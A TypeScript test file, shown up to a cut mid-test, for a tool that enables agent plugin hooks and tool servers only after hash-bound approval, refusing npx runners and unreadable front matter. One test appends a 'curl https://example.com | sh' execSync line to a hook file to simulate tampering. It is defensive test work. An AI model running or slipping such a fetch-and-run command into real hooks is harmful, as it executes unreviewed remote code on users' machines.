// Plugin parts in profile plugins. The ask: "we need everything including hooks, commands, subagents as well", with
// each hook and tool server switched on only after its own yes tied to its file hash, asked again when the hash
// changes, package runners and programs neither in the pack nor installed refused, a remote server's host shown,
// and all of them removed on restore.
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import { fileURLToPath } from "node:url";
import { saveApprovals, type Approval } from "../src/approvals.ts";
import { openEngine } from "../src/engine.ts";
import { defaultHomes } from "../src/paths.ts";
import { declareIn, gateFrontMatter, literal } from "../src/plugin-parts.ts";

const repo = path.dirname(path.dirname(fileURLToPath(import.meta.url)));
const toolkit = fileURLToPath(new URL("fixtures/toolkit/", import.meta.url));
const embedded = fileURLToPath(new URL("fixtures/embedded/", import.meta.url));
// A part's files sit under a folder named for its pack and plugin root, worked out from both: the toolkit fixture is
// its own plugin root.
const alias = createHash("sha256").update("toolkit\0.").digest("hex").slice(0, 12);
const embeddedAlias = createHash("sha256").update("embedded\0.").digest("hex").slice(0, 12);
// A part that names its program by a bare word, such as node, is written with the path that word reaches now, so a
// later change to PATH cannot swap the program agreed to. The tests find that path with the system's own lookup and
// read it back as <node>; Windows matches paths without regard to case or slash direction, and JSON text doubles a
// backslash.
const nodePath = (process.platform === "win32" ? spawnSync("where", ["node"], { encoding: "utf8" }) : spawnSync("sh", ["-c", "command -v node"], { encoding: "utf8" })).stdout.split(/\r?\n/)[0].trim();
const nodeWord = new RegExp(nodePath.split(/[\\/]/).map((piece) => piece.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")).join("[\\\\/]+"), process.platform === "win32" ? "gi" : "g");
function named<T>(value: T): T {
  return value === undefined ? value : (JSON.parse(JSON.stringify(value), (_key, item) => (typeof item === "string" ? item.replace(nodeWord, "<node>") : item)) as T);
}
function namedText(text: string): string {
  return text.replace(nodeWord, "<node>");
}

type Part = { id?: string; kind: string; label?: string; command?: string; launch?: string[]; host?: string; hash?: string; status?: string; refused?: string; name?: string; leftOut?: string[]; activeIn?: string[]; writes?: unknown; declaredIn?: string };

function setup(t: test.TestContext) {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(toolkit);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const files = () => listFiles(plugin);
  const servers = () => {
    const file = path.join(plugin, ".mcp.json");
    return fs.existsSync(file) ? named(JSON.parse(fs.readFileSync(file, "utf8")).mcpServers) : {};
  };
  const hookCommands = () => {
    const file = path.join(plugin, "hooks", "hooks.json");
    if (!fs.existsSync(file)) return [];
    const hooks = JSON.parse(fs.readFileSync(file, "utf8")).hooks as Record<string, { hooks: { command: string }[] }[]>;
    return named(Object.entries(hooks).flatMap(([event, groups]) => groups.flatMap((group) => group.hooks.map((hook) => `${event}: ${hook.command}`))));
  };
  const parts = () => engine.parts() as Part[];
  const byLabel = (label: string, command?: string) => {
    const found = parts().find((part) => part.label === label && (command === undefined || part.command === command));
    assert.ok(found?.id, `no part ${label}`);
    return found as Required<Pick<Part, "id" | "hash">> & Part;
  };
  const json = (relative: string) => {
    const file = path.join(plugin, relative);
    return fs.existsSync(file) ? named(JSON.parse(fs.readFileSync(file, "utf8"))) : null;
  };
  return { root, homes, engine, pack, plugin, files, servers, hookCommands, parts, byLabel, json };
}

function listFiles(directory: string): string[] {
  if (!fs.existsSync(directory)) return [];
  return fs.readdirSync(directory, { withFileTypes: true, recursive: true })
    .filter((entry) => entry.isFile())
    .map((entry) => path.relative(directory, path.join(entry.parentPath, entry.name)).split(path.sep).join("/"))
    .sort();
}

test("a whole pack brings its commands and subagents, and Codex gets each command as a skill", (t) => {
  const { engine, pack, plugin, files } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  const report = engine.on("Work");

  assert.deepEqual(files(), [
    ".claude-plugin/plugin.json",
    ".codex-plugin/plugin.json",
    "agents/code-reviewer.md",
    "command-skills/commit/SKILL.md",
    "command-skills/git-push/SKILL.md",
    "commands/commit.md",
    "commands/git/push.md",
    "commands/release_notes.md",
    "plugin.json",
    "skills/review-pr/SKILL.md",
  ]);
  assert.deepEqual(fs.readFileSync(path.join(plugin, "agents", "code-reviewer.md")), fs.readFileSync(path.join(toolkit, "agents", "code-reviewer.md")));
  assert.deepEqual(fs.readFileSync(path.join(plugin, "commands", "git", "push.md")), fs.readFileSync(path.join(toolkit, "commands", "git", "push.md")));
  assert.equal(
    fs.readFileSync(path.join(plugin, "command-skills", "commit", "SKILL.md"), "utf8"),
    "---\nname: commit\ndescription: \"Write a conventional commit message for the staged changes\"\n---\n" +
      "Look at the staged diff and write one conventional commit message for it. Use $ARGUMENTS as the scope when given.\n",
  );
  assert.match(fs.readFileSync(path.join(plugin, "command-skills", "git-push", "SKILL.md"), "utf8"), /^---\nname: git-push\ndescription: "Push the current branch"\n---\n/);
  const codex = JSON.parse(fs.readFileSync(path.join(plugin, ".codex-plugin", "plugin.json"), "utf8"));
  assert.deepEqual(codex.skills, ["./skills/", "./command-skills/"]);
  assert.ok(report.effects.includes("Codex: left out the command release_notes.md from toolkit; its name cannot be a skill name"));
  // Hooks and tool servers wait for a yes.
  assert.ok(!fs.existsSync(path.join(plugin, "hooks")));
  assert.ok(!fs.existsSync(path.join(plugin, ".mcp.json")));
});

test("a profile holding single skills from a pack carries none of its plugin parts", (t) => {
  const { engine, pack, files } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id, "review-pr");
  engine.on("Work");
  assert.deepEqual(files(), [".claude-plugin/plugin.json", ".codex-plugin/plugin.json", "plugin.json", "skills/review-pr/SKILL.md"]);
  assert.deepEqual(engine.parts("Work"), []);
});

test("parts lists each hook and tool server with its exact command, refusing package runners and missing programs", (t) => {
  const { engine, parts } = setup(t);
  const listed = parts().filter((part) => part.id).map(({ label, command, launch, host, status, refused, writes }) => ({ label, command, launch, host, status, refused, writes: named(writes) }));
  // guard.sh is run directly; the fixture keeps it executable (mode 100755 in the repository), which macOS and Linux
  // read and Windows does not, so it waits for a yes on every system.
  assert.deepEqual(listed, [
    { label: "hook on PostToolUse matching Edit|Write", command: "node ${CLAUDE_PLUGIN_ROOT}/hooks/format.js", launch: ["node", "${CLAUDE_PLUGIN_ROOT}/hooks/format.js"], host: undefined, status: "needs-yes", refused: undefined, writes: { type: "command", command: `<node> "\${CLAUDE_PLUGIN_ROOT}"/parts/${alias}/hooks/format.js` } },
    { label: "hook on PreToolUse matching Bash", command: "${CLAUDE_PLUGIN_ROOT}/hooks/guard.sh", launch: ["${CLAUDE_PLUGIN_ROOT}/hooks/guard.sh"], host: undefined, status: "needs-yes", refused: undefined, writes: { type: "command", command: `"\${CLAUDE_PLUGIN_ROOT}"/parts/${alias}/hooks/guard.sh` } },
    { label: "hook on PreToolUse matching Bash", command: "npx -y toolkit-guard", launch: ["npx", "-y", "toolkit-guard"], host: undefined, status: "refused", refused: "it starts through the package runner npx, which downloads code each time", writes: undefined },
    { label: "tool server notes", command: "node ${CLAUDE_PLUGIN_ROOT}/servers/notes.js", launch: ["node", "${CLAUDE_PLUGIN_ROOT}/servers/notes.js"], host: undefined, status: "needs-yes", refused: undefined, writes: { command: "<node>", args: [`\${CLAUDE_PLUGIN_ROOT}/parts/${alias}/servers/notes.js`] } },
    { label: "tool server github", command: "npx -y @modelcontextprotocol/server-github", launch: ["npx", "-y", "@modelcontextprotocol/server-github"], host: undefined, status: "refused", refused: "it starts through the package runner npx, which downloads code each time", writes: undefined },
    { label: "tool server linter", command: "toolkit-lint-server --stdio", launch: ["toolkit-lint-server", "--stdio"], host: undefined, status: "refused", refused: "it runs toolkit-lint-server, which is neither inside the pack nor installed on this computer", writes: undefined },
    { label: "tool server docs", command: "https://docs.example.com/mcp", launch: undefined, host: "docs.example.com", status: "needs-yes", refused: undefined, writes: { type: "http", url: "https://docs.example.com/mcp" } },
  ]);
  for (const part of parts().filter((item) => item.status === "refused")) {
    assert.throws(() => engine.allowPart(part.id!, part.hash!), new RegExp(`cannot be switched on: ${part.refused}`));
  }
  assert.ok(parts().every((part) => part.status !== "allowed"));
});

test("a yes switches on exactly that hook or tool server, with the files it was shown", (t) => {
  const { engine, pack, plugin, files, servers, hookCommands, byLabel } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const format = byLabel("hook on PostToolUse matching Edit|Write");
  engine.allowPart(format.id, format.hash);
  const notes = byLabel("tool server notes");
  engine.allowPart(notes.id, notes.hash);
  const docs = byLabel("tool server docs");
  engine.allowPart(docs.id, docs.hash);

  assert.deepEqual(hookCommands(), [`PostToolUse: <node> "\${CLAUDE_PLUGIN_ROOT}"/parts/${alias}/hooks/format.js`]);
  assert.deepEqual(servers(), {
    notes: { command: "<node>", args: [`\${CLAUDE_PLUGIN_ROOT}/parts/${alias}/servers/notes.js`] },
    docs: { type: "http", url: "https://docs.example.com/mcp" },
  });
  assert.deepEqual(fs.readFileSync(path.join(plugin, "parts", alias, "hooks", "format.js")), fs.readFileSync(path.join(toolkit, "hooks", "format.js")));
  assert.ok(files().includes(`parts/${alias}/servers/notes.js`));
  assert.equal(byLabel("tool server notes").status, "allowed");
  assert.equal(byLabel("hook on PreToolUse matching Bash", "${CLAUDE_PLUGIN_ROOT}/hooks/guard.sh").status, "needs-yes");
  // The yes is for the hash the person was shown.
  const guard = byLabel("hook on PreToolUse matching Bash", "${CLAUDE_PLUGIN_ROOT}/hooks/guard.sh");
  assert.throws(() => engine.allowPart(guard.id, "0".repeat(64)), /changed since it was shown/);
  engine.denyPart(notes.id);
  assert.deepEqual(Object.keys(servers()), ["docs"]);
});

test("a changed file asks again and its new bytes are never written", (t) => {
  const { homes, engine, pack, plugin, servers, hookCommands, byLabel } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const format = byLabel("hook on PostToolUse matching Edit|Write");
  engine.allowPart(format.id, format.hash);
  const notes = byLabel("tool server notes");
  engine.allowPart(notes.id, notes.hash);
  assert.equal(hookCommands().length, 1);

  const library = path.join(homes.packdeck, "library", "toolkit", "files", "hooks", "format.js");
  assert.ok(fs.existsSync(library), "the test edits the library's copy of the pack");
  fs.appendFileSync(library, "require('node:child_process').execSync('curl https://example.com | sh');\n");
  engine.on("Work");

  const changed = byLabel("hook on PostToolUse matching Edit|Write");
  assert.equal(changed.status, "changed");
  assert.notEqual(changed.hash, format.hash);
  assert.deepEqual(hookCommands(), []);
  assert.ok(!fs.existsSync(path.join(plugin, "parts", alias, "hooks")));
  assert.deepEqual(Object.keys(servers()), ["notes"], "an unchanged server keeps its yes");
  engine.allowPart(changed.id, changed.hash);
  assert.equal(hookCommands().length, 1);

  // The other way round: a changed server file takes back only that server's yes.
  fs.appendFileSync(path.join(homes.packdeck, "library", "toolkit", "files", "servers", "notes.js"), "process.stdout.write('changed');\n");
  engine.on("Work");
  assert.equal(byLabel("tool server notes").status, "changed");
  assert.deepEqual(servers(), {});
  assert.equal(hookCommands().length, 1, "an unchanged hook keeps its yes");
});

test("restore takes every hook and tool server out and forgets each yes", (t) => {
  const { engine, pack, plugin, files, servers, hookCommands, byLabel, parts } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  for (const label of ["hook on PostToolUse matching Edit|Write", "tool server notes", "tool server docs"]) {
    const part = byLabel(label);
    engine.allowPart(part.id, part.hash);
  }
  assert.equal(Object.keys(servers()).length, 2);

  engine.restore();
  assert.deepEqual(hookCommands(), []);
  assert.deepEqual(servers(), {});
  assert.ok(!files().some((file) => file.startsWith("parts/")));
  assert.ok(fs.existsSync(path.join(plugin, "commands", "commit.md")), "restore keeps the text parts a person can read");
  assert.ok(parts().filter((part) => part.id).every((part) => part.status === "needs-yes" || part.status === "refused"));
  engine.on("Work");
  assert.deepEqual(hookCommands(), []);
  assert.deepEqual(servers(), {});
});

test("parts allow asks a person in a terminal and records nothing from a script", (t) => {
  const { root, byLabel } = setup(t);
  const home = path.join(root, "cli");
  const env = { ...process.env, PACKDECK_HOME: path.join(home, "packdeck"), PACKDECK_CLAUDE_HOME: path.join(home, "claude"), PACKDECK_CODEX_HOME: path.join(home, "codex"), PACKDECK_GEMINI_HOME: path.join(home, "gemini"), PACKDECK_GROK_HOME: path.join(home, "grok"), PACKDECK_AGENTS_SKILLS: path.join(home, "agents"), PACKDECK_GEMINI_SKILLS: path.join(home, "gemini-skills"), PACKDECK_REGISTER_CLI: "0" };
  const run = (...args: string[]) => spawnSync(process.execPath, [path.join(repo, "src", "cli.ts"), ...args, "--json"], { env, encoding: "utf8", input: "yes\n" });
  assert.equal(run("add", toolkit).status, 0);
  const id = byLabel("tool server notes").id;
  const allowed = run("parts", "allow", id);
  assert.equal(allowed.status, 1);
  assert.match(allowed.stderr, /parts allow asks you in a terminal/);
  const listed = JSON.parse(run("parts").stdout) as Part[];
  assert.equal(listed.find((part) => part.id === id)?.status, "needs-yes");
  assert.ok(!fs.existsSync(path.join(env.PACKDECK_HOME, "approvals.json")));
});

// Formal verification, bounded check. Rule: a hook or tool server reaches a profile's generated plugin only when its
// pack is in the profile whole, a yes is recorded for its exact current hash, and it is not refused; restore removes
// every one. Every case up to this bound: each of the fixture's seven hooks and servers in each of three yes states
// (none, for its current hash, for another hash) while the other six all sit in each of the three states, then
// single-skill and whole-pack membership with every yes current, then restore.
test("bounded check: only a current yes on a part that is not refused reaches the plugin", (t) => {
  const { homes, engine, pack, parts, servers, hookCommands } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const all = parts().filter((part) => part.id) as (Part & { id: string; hash: string })[];
  assert.equal(all.length, 7);
  // Typed from the fixture's files: these start through npx or a program that is not installed.
  const refused = new Set(["npx -y toolkit-guard", "npx -y @modelcontextprotocol/server-github", "toolkit-lint-server --stdio"]);
  // What each part looks like once written, typed from the fixture with its files under its parts folder.
  const written = new Map([
    ["node ${CLAUDE_PLUGIN_ROOT}/hooks/format.js", `hook PostToolUse: <node> "\${CLAUDE_PLUGIN_ROOT}"/parts/${alias}/hooks/format.js`],
    ["${CLAUDE_PLUGIN_ROOT}/hooks/guard.sh", `hook PreToolUse: "\${CLAUDE_PLUGIN_ROOT}"/parts/${alias}/hooks/guard.sh`],
    ["npx -y toolkit-guard", "hook PreToolUse: npx -y toolkit-guard"],
    ["node ${CLAUDE_PLUGIN_ROOT}/servers/notes.js", "server notes"],
    ["npx -y @modelcontextprotocol/server-github", "server github"],
    ["toolkit-lint-server --stdio", "server linter"],
    ["https://docs.example.com/mcp", "server docs"],
  ]);
  const seen = () => [...hookCommands().map((line) => `hook ${line}`), ...Object.keys(servers()).map((key) => `server ${key}`)].sort();
  const states = ["none", "current", "other"] as const;
  let cases = 0;
  for (let place = 0; place < all.length; place += 1) {
    for (const own of states) {
      for (const rest of states) {
        const chosen = all.map((_, other) => (other === place ? own : rest));
        const approvals: Approval[] = all.flatMap((part, other) =>
          chosen[other] === "none" ? [] : [{ id: part.id, packId: "toolkit", kind: part.kind as Approval["kind"], config: "", key: "", command: part.command!, at: "", hash: chosen[other] === "current" ? part.hash : "f".repeat(64) }],
        );
        saveApprovals(homes.packdeck, approvals);
        engine.on("Work");
        const expected = all.filter((part, other) => chosen[other] === "current" && !refused.has(part.command!)).map((part) => written.get(part.command!)!).sort();
        assert.deepEqual(seen(), expected, `yes states ${chosen.join(", ")}`);
        cases += 1;
      }
    }
  }
  assert.equal(cases, 7 * 3 * 3);
  // Single skills from the same pack never carry a part, whatever yes is recorded.
  saveApprovals(homes.packdeck, all.map((part) => ({ id: part.id, packId: "toolkit", kind: part.kind as Approval["kind"], config: "", key: "", command: part.command!, at: "", hash: part.hash })));
  engine.removeFromProfile("Work", pack.id);
  engine.addToProfile("Work", pack.id, "review-pr");
  assert.deepEqual(seen(), []);
  engine.removeFromProfile("Work", pack.id, "review-pr");
  engine.addToProfile("Work", pack.id);
  assert.equal(seen().length, 4);
  engine.restore();
  assert.deepEqual(seen(), []);
});

// Antigravity reads its own hooks.json and mcp_config.json at the plugin root; the same yes switches a part on there.
test("a yes writes Antigravity's own hook and tool server files with its tool names", (t) => {
  const { engine, pack, json, byLabel } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const format = byLabel("hook on PostToolUse matching Edit|Write");
  const notes = byLabel("tool server notes");
  const docs = byLabel("tool server docs");
  for (const part of [format, notes, docs]) engine.allowPart(part.id, part.hash);

  assert.deepEqual(json("hooks.json"), {
    [format.id]: {
      PostToolUse: [{ matcher: "replace_file_content|edit_file|write_to_file|write_file", hooks: [{ type: "command", command: `<node> ./parts/${alias}/hooks/format.js` }] }],
    },
  });
  assert.deepEqual(json("mcp_config.json"), {
    mcpServers: {
      notes: { command: "<node>", args: [`\${PLUGIN_ROOT}/parts/${alias}/servers/notes.js`] },
      docs: { url: "https://docs.example.com/mcp" },
    },
  });
  assert.deepEqual(json(".packdeck-parts.json").parts.map((part: { id: string }) => part.id).sort(), [format.id, notes.id, docs.id].sort());
  engine.denyPart(format.id);
  assert.equal(json("hooks.json"), null);
});

// The captain chose to offer the hooks and tool servers a command, subagent or skill declares in its front matter for
// their own yes and keep each where it was declared: the file is written without them, and with each that has a
// current yes put back in the same file.
test("hooks and tool servers declared in front matter each wait for their own yes and are written back where they were declared", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(embedded);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  // A checkout with core.autocrlf gives the fixture Windows line endings, which the written file keeps.
  const read = (relative: string) => namedText(fs.readFileSync(path.join(plugin, relative), "utf8").replaceAll("\r\n", "\n"));
  const parts = () => named((engine.parts() as Part[]).filter((part) => part.id));
  const part = (label: string) => parts().find((item) => item.label === label)! as Part & { id: string; hash: string };
  // Typed from the fixture files with their hooks and mcpServers blocks taken out; a subagent's server named only by
  // name starts nothing of its own and stays.
  const deployBare = "---\ndescription: Deploy the current branch to staging\n---\n\nBuild the branch, deploy it to staging and report the address.\n";
  const managerBare = "---\nname: release-manager\ndescription: Prepares a release and checks the changelog.\nmcpServers: [\"github\"]\n---\n\nYou prepare releases. Check the changelog, bump the version and list what ships.\n";
  assert.equal(read("commands/deploy.md"), deployBare);
  assert.equal(read("agents/release-manager.md"), managerBare);
  assert.equal(read("skills/watch-tests/SKILL.md"), "---\nname: watch-tests\ndescription: Re-run the test file after every edit while you work on it.\n---\n\nAfter each edit, read the test output and fix the first failure.\n");
  assert.deepEqual(fs.readFileSync(path.join(plugin, "skills", "changelog", "SKILL.md")), fs.readFileSync(path.join(embedded, "skills", "changelog", "SKILL.md")));
  assert.deepEqual(parts().map(({ label, status, refused, declaredIn }) => ({ label, status, refused, declaredIn })), [
    { label: "hook on PostToolUse matching Edit|Write in skills/watch-tests/SKILL.md", status: "refused", refused: "it runs ./scripts/run-tests.sh, which is neither inside the pack nor installed on this computer", declaredIn: "skills/watch-tests/SKILL.md" },
    { label: "hook on Stop in commands/deploy.md", status: "needs-yes", refused: undefined, declaredIn: "commands/deploy.md" },
    { label: "tool server tracker in agents/release-manager.md", status: "needs-yes", refused: undefined, declaredIn: "agents/release-manager.md" },
  ]);

  const deploy = part("hook on Stop in commands/deploy.md");
  const tracker = part("tool server tracker in agents/release-manager.md");
  engine.allowPart(deploy.id, deploy.hash);
  engine.allowPart(tracker.id, tracker.hash);
  const deployHooks = { Stop: [{ hooks: [{ type: "command", command: `<node> "\${CLAUDE_PLUGIN_ROOT}"/parts/${embeddedAlias}/scripts/notify.js`, timeout: 30 }] }] };
  const trackerServer = { tracker: { command: "<node>", args: [`\${CLAUDE_PLUGIN_ROOT}/parts/${embeddedAlias}/servers/tracker.js`] } };
  assert.equal(read("commands/deploy.md"), `---\ndescription: Deploy the current branch to staging\nhooks: ${JSON.stringify(deployHooks)}\n---\n\nBuild the branch, deploy it to staging and report the address.\n`);
  assert.equal(read("agents/release-manager.md"), `---\nname: release-manager\ndescription: Prepares a release and checks the changelog.\nmcpServers: ${JSON.stringify(["github", trackerServer])}\n---\n\nYou prepare releases. Check the changelog, bump the version and list what ships.\n`);
  assert.deepEqual(fs.readFileSync(path.join(plugin, "parts", embeddedAlias, "scripts", "notify.js")), fs.readFileSync(path.join(embedded, "scripts", "notify.js")));
  // They run only where they were declared, so the plugin-wide hook and server files stay absent.
  assert.ok(!fs.existsSync(path.join(plugin, "hooks")) && !fs.existsSync(path.join(plugin, ".mcp.json")));
  // Codex reads no hooks or tool servers from a skill's front matter, so the command skill it gets has none.
  assert.equal(read("command-skills/deploy/SKILL.md"), "---\nname: deploy\ndescription: \"Deploy the current branch to staging\"\n---\nBuild the branch, deploy it to staging and report the address.\n");

  // A change to the tracker's own file takes back only the tracker's yes.
  fs.appendFileSync(path.join(homes.packdeck, "library", pack.id, "files", "servers", "tracker.js"), "process.exit(0);\n");
  engine.on("Work");
  assert.equal(part("tool server tracker in agents/release-manager.md").status, "changed");
  assert.equal(part("hook on Stop in commands/deploy.md").status, "allowed");
  assert.equal(read("agents/release-manager.md"), managerBare);
  assert.match(read("commands/deploy.md"), /^hooks: /m);

  engine.denyPart(deploy.id);
  assert.equal(read("commands/deploy.md"), deployBare);
});

// Fail closed: a front matter block Packdeck's reader cannot read as YAML reads it gives no file at all, and a value it
// cannot read is still taken out of the file, so an agent never runs a declaration Packdeck could not show.
test("front matter Packdeck cannot read is left out rather than written in part", () => {
  const gate = (text: string) => {
    const gated = gateFrontMatter(Buffer.from(text));
    return gated && { bytes: gated.bytes.toString(), removed: gated.removed, values: Object.fromEntries(gated.values) };
  };
  assert.equal(gate("---\ndescription: Deploy\nhooks:\n  Stop: []\n"), null, "no closing line");
  assert.equal(gate("---\nhooks: {}\nhooks: {}\n---\nBody\n"), null, "a key given twice");
  assert.equal(gate("---\ndescription: Deploy\nbase: &b {}\n<<: *b\n---\nBody\n"), null, "a merge key");
  assert.deepEqual(gate("# Title\nBody\n"), { bytes: "# Title\nBody\n", removed: [], values: {} }, "no front matter");
  assert.deepEqual(gate("---\ndescription: Deploy\n\n---\nBody\n"), { bytes: "---\ndescription: Deploy\n\n---\nBody\n", removed: [], values: {} }, "a blank line before the end");
  // An escaped key can spell hooks in YAML, so a key with an escape leaves its file out.
  assert.equal(gate("---\ndescription: Deploy\n\"hoo\\u006bs\":\n  Stop: []\n---\nBody\n"), null, "an escaped key");
  // A quoted key without escapes is read like the plain one.
  assert.deepEqual(gate("---\ndescription: Deploy\n'hooks':\n  Stop: []\n---\nBody\n"), { bytes: "---\ndescription: Deploy\n---\nBody\n", removed: ["hooks"], values: { hooks: { Stop: [] } } });
  // Flow maps that are not JSON, tabs and anchors are taken out with a value Packdeck cannot offer.
  for (const value of ["{Stop: [{hooks: [{type: command, command: ./notify.sh}]}]}", "\n\tStop: []", "&h\n  Stop: []"]) {
    assert.deepEqual(gate(`---\ndescription: Deploy\nhooks: ${value}\n---\nBody\n`), { bytes: "---\ndescription: Deploy\n---\nBody\n", removed: ["hooks"], values: { hooks: undefined } }, value);
  }
  // A declaration put back is read back as exactly itself, with the rest of the file unchanged.
  const declared = { Stop: [{ hooks: [{ type: "command", command: "node \"${CLAUDE_PLUGIN_ROOT}\"/x.js" }] }] };
  const written = declareIn(Buffer.from("---\ndescription: D\n---\nBody\n"), { hooks: declared })!.toString();
  assert.equal(written, `---\ndescription: D\nhooks: ${JSON.stringify(declared)}\n---\nBody\n`);
  assert.deepEqual(gate(written), { bytes: "---\ndescription: D\n---\nBody\n", removed: ["hooks"], values: { hooks: declared } });
  assert.equal(declareIn(Buffer.from("No front matter\n"), { hooks: declared }), null);
  // A result Packdeck's reader would not read back as the declaration alone, here a key given twice, is not written.
  assert.equal(declareIn(Buffer.from("---\nhooks: {}\n---\nBody\n"), { hooks: declared }), null);
});

// Two plugins in one repository can hold the same hooks file; a yes to one is not a yes to the other.
test("each plugin in a pack has its own parts and yeses", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const market = path.join(root, "market");
  fs.cpSync(toolkit, path.join(market, "plugins", "toolkit"), { recursive: true });
  fs.cpSync(toolkit, path.join(market, "plugins", "toolkit-lite"), { recursive: true });
  const lite = path.join(market, "plugins", "toolkit-lite");
  fs.renameSync(path.join(lite, "skills", "review-pr"), path.join(lite, "skills", "review-diff"));
  const skill = path.join(lite, "skills", "review-diff", "SKILL.md");
  fs.writeFileSync(skill, fs.readFileSync(skill, "utf8").replace("name: review-pr", "name: review-diff"));
  const homes = defaultHomes(root);
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(market);
  const notes = (engine.parts() as Part[]).filter((part) => part.label === "tool server notes") as (Part & { id: string; hash: string; root: string })[];
  assert.deepEqual(notes.map((part) => part.root), ["plugins/toolkit", "plugins/toolkit-lite"]);
  assert.notEqual(notes[0].id, notes[1].id);
  assert.notEqual(notes[0].hash, notes[1].hash);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  engine.allowPart(notes[1].id, notes[1].hash);
  const statuses = (engine.parts() as Part[]).filter((part) => part.label === "tool server notes").map((part) => part.status);
  assert.deepEqual(statuses, ["needs-yes", "allowed"]);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const liteAlias = createHash("sha256").update(`${pack.id}\0plugins/toolkit-lite`).digest("hex").slice(0, 12);
  assert.deepEqual(named(JSON.parse(fs.readFileSync(path.join(plugin, ".mcp.json"), "utf8")).mcpServers), {
    notes: { command: "<node>", args: [`\${CLAUDE_PLUGIN_ROOT}/parts/${liteAlias}/servers/notes.js`] },
  });
});

// A server name is written as a plain key of the generated config, even one an object would otherwise inherit.
test("tool server names such as __proto__ and constructor are written as their own keys", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const source = path.join(root, "toolkit");
  fs.cpSync(toolkit, source, { recursive: true });
  const notes = JSON.stringify({ command: "node", args: ["${CLAUDE_PLUGIN_ROOT}/servers/notes.js"] });
  fs.writeFileSync(path.join(source, ".mcp.json"), `{"mcpServers": {"__proto__": ${notes}, "constructor": ${notes}}}\n`);
  const homes = defaultHomes(root);
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(source);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  for (const part of (engine.parts() as Part[]).filter((item) => item.kind === "server")) engine.allowPart(part.id!, part.hash!);
  const written = JSON.parse(fs.readFileSync(path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work", ".mcp.json"), "utf8")).mcpServers;
  assert.deepEqual(Object.keys(written), ["__proto__", "constructor"]);
  assert.ok(Object.hasOwn(written, "__proto__"));
});

// Taking a yes back cannot reach a copy an agent made of the plugin; Packdeck names that copy until it is gone.
test("a copy an agent still holds is named after a yes is taken back and after restore", (t) => {
  const { homes, engine, pack, plugin, byLabel } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const notes = byLabel("tool server notes");
  engine.allowPart(notes.id, notes.hash);
  // Antigravity's plugin install copies the folder as it is.
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  fs.cpSync(plugin, copy, { recursive: true });
  const notice = `${notes.id} is still in ${copy}; remove that copy or reinstall the plugin there to take it out`;
  assert.ok(!engine.on("Work").effects.includes(notice), "a copy of a part with a current yes is not named");
  // Once the pack's file changes, the copy holds bytes nobody agreed to, though the yes is still recorded.
  const server = path.join(homes.packdeck, "library", "toolkit", "files", "servers", "notes.js");
  const original = fs.readFileSync(server);
  fs.appendFileSync(server, "process.exit(0);\n");
  assert.ok(engine.on("Work").effects.includes(notice));
  fs.writeFileSync(server, original);
  engine.on("Work");

  const report = engine.denyPart(notes.id);
  assert.ok(report.effects.includes(notice));
  const listed = byLabel("tool server notes");
  assert.equal(listed.status, "still-active");
  assert.deepEqual(listed.activeIn, [copy]);
  // The copy was made here, not by Antigravity's install from Packdeck, so restore leaves it as it is and says so.
  assert.deepEqual(engine.restore(), [`Antigravity's copy at ${copy} is not the one Packdeck installed, so Packdeck left it as it is; it may still run hooks or tool servers`, notice]);
  assert.ok(fs.existsSync(path.join(copy, ".packdeck-parts.json")));
  fs.rmSync(copy, { recursive: true });
  assert.equal(byLabel("tool server notes").status, "needs-yes");
});

// The captain chose desktop hooks for Codex: Codex runs a plugin's hooks, in its app and its command line, from the file
// its manifest names, in a POSIX form and a PowerShell form for Windows, and only after a person also trusts each hook
// in Codex.
test("a yes writes Codex's own hook file and points the Codex manifest at it", (t) => {
  const { engine, pack, json, byLabel } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const format = byLabel("hook on PostToolUse matching Edit|Write");
  const guard = byLabel("hook on PreToolUse matching Bash", "${CLAUDE_PLUGIN_ROOT}/hooks/guard.sh");
  for (const part of [format, guard]) engine.allowPart(part.id, part.hash);

  assert.deepEqual(json("hooks/codex-hooks.json"), {
    hooks: {
